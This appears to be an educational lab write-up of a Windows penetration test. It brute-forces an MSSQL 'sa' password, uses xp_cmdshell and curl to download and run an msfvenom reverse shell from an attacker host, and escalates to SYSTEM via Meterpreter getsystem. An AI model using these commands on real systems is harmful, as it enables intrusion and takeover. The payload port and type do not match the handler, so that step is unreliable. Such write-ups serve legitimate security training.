# SINK – Cybersecurity Lab

## 📌 Overview

Sink is a hands-on Windows penetration testing lab focused on network enumeration, MSSQL service analysis, password auditing, database authentication, remote code execution, Windows privilege enumeration, and privilege escalation through SeImpersonatePrivilege.

The objective was to identify exposed Windows services, discover the MSSQL service running on port 1433, perform password auditing against the SQL Server administrator account using Hydra, obtain valid MSSQL credentials, access the database using Impacket, execute operating system commands through the `xp_cmdshell` procedure, establish a Meterpreter session, identify SeImpersonatePrivilege, escalate privileges using Named Pipe Impersonation, and obtain NT AUTHORITY\SYSTEM access.

## 🎯 Objectives

- Identify open ports and running services.
- Perform full TCP port scanning using Nmap.
- Identify exposed Windows services.
- Discover the MSSQL service running on port 1433.
- Identify the default MSSQL administrator account.
- Perform MSSQL password auditing using Hydra.
- Discover valid MSSQL credentials.
- Authenticate to Microsoft SQL Server using Impacket.
- Enumerate available databases.
- Investigate SQL Server command execution capabilities.
- Generate a Windows reverse-shell executable using MSFvenom.
- Host the payload using a Python HTTP server.
- Download the payload onto the target using SQL `xp_cmdshell`.
- Execute the downloaded payload.
- Establish a Meterpreter session.
- Identify the MSSQL service account.
- Enumerate Windows system information.
- Identify SeImpersonatePrivilege.
- Investigate Windows privilege escalation opportunities.
- Perform privilege escalation using Meterpreter getsystem.
- Obtain NT AUTHORITY\SYSTEM access.
- Navigate to the Administrator desktop.
- Retrieve the final flag.

## 🖥️ Lab Information

| Detail | Information |
|---|---|
| Machine Name | Sink |
| Hostname | SINK |
| Target IP | 10.0.0.108 |
| Operating System | Windows Server 2019 |
| Domain | N/A |
| Initial Credentials | sa:Passw0rd! |
| Database Service | Microsoft SQL Server |
| SQL Server Version | SQL Server 2016 SP2 |
| SQL Server Instance | SINK\SQLEXPRESS |
| SQL Server Build | 13.0.5026 |
| MSSQL Port | 1433 |
| SMB Ports | 139, 445 |
| MSRPC Port | 135 |
| WinRM Port | 5985 |
| Additional Services | WSDAPI, WSMAN |
| Initial Access | MSSQL Authentication |
| SQL Account | sa |
| Remote Code Execution | xp_cmdshell |
| Initial Shell | Meterpreter |
| Initial Shell User | NT Service\MSSQL$SQLEXPRESS |
| Privilege | SeImpersonatePrivilege |
| Privilege Escalation | Named Pipe Impersonation |
| Final Access | NT AUTHORITY\SYSTEM |
| Final Flag Location | Administrator Desktop |
| Final Flag | 967e60f951df6fe4c036e9fca9987494 |

## 🛠️ Tools Used

- Nmap – Network and port scanning
- Hydra – MSSQL password auditing
- RockYou Wordlist – Password auditing
- Impacket MSSQL Client – SQL Server authentication
- Microsoft SQL Server – Database enumeration
- SQL xp_cmdshell – Operating system command execution
- MSFvenom – Windows payload generation
- Python HTTP Server – Payload hosting
- Curl – Payload downloading
- Metasploit Framework – Reverse connection handling
- Multi/Handler – Meterpreter session establishment
- Meterpreter – Remote Windows shell
- winPEAS – Windows privilege enumeration
- getuid – User identity enumeration
- getprivs – Windows privilege enumeration
- getsystem – Privilege escalation
- Windows CMD – System and file enumeration

## 🔍 Methodology

### 1. Network Enumeration – Nmap

Started with a full TCP port scan against the target to identify open ports and running services.

```bash
nmap -p- 10.0.0.108
```

The scan identified several open ports:

| Port | Service |
|---|---|
| 135 | MSRPC |
| 139 | NetBIOS-SSN |
| 445 | Microsoft-DS (SMB) |
| 1433 | MS-SQL-S |
| 5357 | WSDAPI |
| 5985 | WSMAN |
| 47001 | WinRM |

Additional high-numbered ports were also identified.

Important findings:

- The target was identified as a Windows machine.
- MSSQL was accessible on port 1433.
- SMB services were running on ports 139 and 445.
- WinRM was accessible on port 5985.
- MSSQL was selected as the primary entry point for further investigation.

### 2. MSSQL Service Analysis

Investigated the Microsoft SQL Server service running on port 1433.

Before performing authentication testing, researched the default administrative account used by Microsoft SQL Server.

Identified:

```text
Username: sa
Full Form: System Administrator
```

The `sa` account is the built-in SQL Server administrative account.

It was selected as the username for password auditing.

### 3. MSSQL Password Auditing – Hydra

Used Hydra to perform password auditing against the MSSQL service.

The RockYou wordlist was used to test possible passwords for the `sa` account.

Executed:

```bash
hydra -l sa -P /usr/share/wordlists/rockyou.txt 1433 -V mssql://10.0.0.108
```

The attack tested password combinations against the SQL Server authentication service.

Finding:

Hydra successfully identified valid credentials:

```text
Username: sa
Password: Passw0rd!
```

The recovered credentials provided administrative authentication to the MSSQL service.

### 4. MSSQL Authentication – Impacket

Used the Impacket MSSQL client to connect to the target database using the recovered credentials.

Executed:

```bash
impacket-mssqlclient sa:'Passw0rd!'@10.0.0.108
```

Finding:

- Successfully authenticated to Microsoft SQL Server.
- Identified the SQL Server instance as `SINK\SQLEXPRESS`.
- Confirmed Microsoft SQL Server 2016 SP2.
- Successfully accessed the master database.

The SQL Server connection was established successfully.

### 5. Database Enumeration

After authentication, investigated the available databases.

Executed:

```sql
SELECT name FROM sys.databases;
```

The database enumeration identified:

| Database |
|---|
| master |
| tempdb |
| model |
| msdb |

These are the standard SQL Server system databases.

The successful authentication confirmed that the `sa` account had administrative database access.

### 6. Remote Code Execution Preparation – MSFvenom

To obtain operating system access through the SQL Server service, prepared a Windows reverse-shell executable.

Used MSFvenom to generate the payload:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.0.0.71 LPORT=9999 -f exe -o wi.exe
```

Payload information:

| Parameter | Value |
|---|---|
| Payload Format | Windows EXE |
| Architecture | x64 |
| LHOST | 10.0.0.71 |
| LPORT | 9999 |
| Output File | wi.exe |

The generated executable was saved as:

```text
wi.exe
```

### 7. Payload Hosting – Python HTTP Server

Started a Python HTTP server on the attacking Kali machine to host the generated executable.

Executed:

```bash
python -m http.server 80
```

The HTTP server was made available at:

```text
http://10.0.0.71:80
```

The Windows target would use this server to download the generated executable.

### 8. Remote Command Execution – SQL xp_cmdshell

Returned to the Impacket MSSQL client session.

Used the SQL Server `xp_cmdshell` procedure to execute Windows operating system commands.

First, instructed the target to download the payload using Curl:

```sql
EXEC xp_cmdshell 'curl.exe -L http://10.0.0.71/wi.exe -o C:\Windows\Tasks\wi.exe';
```

The executable was saved to:

```text
C:\Windows\Tasks\wi.exe
```

Next, executed the downloaded payload through `xp_cmdshell`:

```sql
EXEC xp_cmdshell 'C:\Windows\Tasks\wi.exe';
```

Finding:

- Successfully used SQL Server command execution functionality.
- Downloaded the Windows executable onto the target.
- Executed the payload through the SQL Server service context.

This provided the execution mechanism required to establish remote access.

### 9. Meterpreter Listener Configuration – Metasploit

Started the Metasploit Framework:

```bash
msfconsole
```

Selected the multi-handler module:

```text
use exploit/multi/handler
```

Configured the Meterpreter reverse TCP payload:

```text
set payload windows/x64/meterpreter/reverse_tcp
```

Configured the listening address:

```text
set LHOST 10.0.0.71
```

Configured the listening port:

```text
set LPORT 4444
```

Started the listener:

```text
run
```

Finding:

- The target connected back to the attacking machine.
- A Meterpreter session was successfully established.
- Remote Windows command execution was achieved.

### 10. Initial User Enumeration – getuid

After establishing the Meterpreter session, identified the current user context.

Executed:

```text
getuid
```

Output:

```text
NT Service\MSSQL$SQLEXPRESS
```

Finding:

The Meterpreter session was running under the Microsoft SQL Server service account.

This indicated that the initial shell had limited privileges compared with the Windows SYSTEM account.

### 11. Windows Privilege Escalation Enumeration

Investigated the target's Windows security configuration.

The report documents downloading `winPEASany.exe` as a Windows privilege-enumeration step.

The tool was used to investigate potential privilege escalation opportunities.

The Meterpreter session was also used to inspect the available Windows security privileges.

### 12. Privilege Escalation – SeImpersonatePrivilege

Investigated the available privilege escalation techniques.

The SQL Server service account context provided an opportunity to investigate token impersonation vulnerabilities.

The relevant Windows privilege was:

```text
SeImpersonatePrivilege
```

This privilege can allow a process to impersonate another security token under appropriate conditions.

It is particularly important when investigating Windows privilege escalation through named pipe impersonation.

### 13. Privilege Escalation – Meterpreter getsystem

Used Meterpreter's built-in privilege escalation functionality.

Executed:

```text
getsystem
```

Finding:

Meterpreter successfully escalated privileges using:

```text
Technique 5 – Named Pipe Impersonation (PrintSpooler variant)
```

The privilege escalation succeeded without requiring a separate kernel exploit.

### 14. SYSTEM Access Verification

Verified the current user identity after privilege escalation:

```text
getuid
```

Output:

```text
Server username: NT AUTHORITY\SYSTEM
```

Successfully obtained the highest local Windows security context.

This confirmed complete administrative control over the target machine.

## POST-EXPLOITATION

### 15. Administrator Desktop Enumeration

Navigated to the Administrator desktop through the Meterpreter session:

```text
cd Desktop
```

Listed the available files:

```text
ls
```

Discovered the following flag file:

```text
flag.txt.txt
```

Important observation:

The flag file had a double extension.

The filename was:

```text
flag.txt.txt
```

### 16. Final Flag Discovery

Read the final flag using Meterpreter:

```text
cat flag.txt.txt
```

**Final Flag:**

```text
967e60f951df6fe4c036e9fca9987494
```

The final flag was successfully retrieved from the Administrator desktop.

## 📸 Screenshots

Recommended evidence to include in the GitHub repository:

1. Nmap full TCP port scan.
2. Windows open ports and service identification.
3. MSSQL service identification on port 1433.
4. MSSQL `sa` account research.
5. Hydra MSSQL password auditing.
6. Successful credential discovery.
7. Impacket MSSQL authentication.
8. SQL Server instance identification.
9. Database enumeration.
10. MSFvenom payload generation.
11. Python HTTP server execution.
12. SQL xp_cmdshell payload download.
13. Payload execution through xp_cmdshell.
14. Metasploit multi-handler configuration.
15. Successful Meterpreter session.
16. getuid output showing MSSQL service account.
17. winPEASany.exe download and enumeration.
18. SeImpersonatePrivilege identification.
19. Meterpreter getsystem execution.
20. Named Pipe Impersonation success.
21. getuid output showing NT AUTHORITY\SYSTEM.
22. Administrator desktop enumeration.
23. flag.txt.txt discovery.
24. Final flag retrieval.

## 📚 Key Skills Demonstrated

- Network Enumeration
- Nmap Port Scanning
- Windows Service Enumeration
- MSSQL Service Identification
- SQL Server Authentication
- Default Administrative Account Analysis
- Hydra
- Password Auditing
- RockYou Wordlist
- Impacket MSSQL Client
- Database Enumeration
- SQL Query Execution
- xp_cmdshell Analysis
- Remote Command Execution
- MSFvenom
- Windows Payload Generation
- Python HTTP Server
- Curl
- Metasploit Framework
- Multi/Handler Configuration
- Meterpreter Session Management
- Windows System Enumeration
- Windows Service Account Analysis
- winPEAS
- SeImpersonatePrivilege Analysis
- Named Pipe Impersonation
- Meterpreter getsystem
- Windows Privilege Escalation
- NT AUTHORITY\SYSTEM Access
- Windows Post-Exploitation
- Security Documentation

## ⚠️ Security Findings

| Finding | Security Impact |
|---|---|
| Exposed MSSQL service | Allows external SQL Server authentication attempts. |
| Weak MSSQL sa password | May allow unauthorized administrative database access. |
| Excessive MSSQL administrative privileges | May provide control over database server functionality. |
| xp_cmdshell execution enabled | Can allow operating system command execution through SQL Server. |
| SQL Server service account privileges | May provide opportunities for local privilege escalation. |
| SeImpersonatePrivilege enabled | Can provide a potential privilege escalation opportunity through token impersonation. |
| Successful Named Pipe Impersonation | Allows escalation to NT AUTHORITY\SYSTEM in this lab. |

## ⚠️ Disclaimer

This project was performed in a controlled cybersecurity training environment for educational purposes.

All security testing should be conducted only on systems you own or have explicit authorization to assess.

## 👨‍💻 Author

**Kiran Ginjupalli**

Aspiring Cybersecurity Professional | VAPT | Windows Security
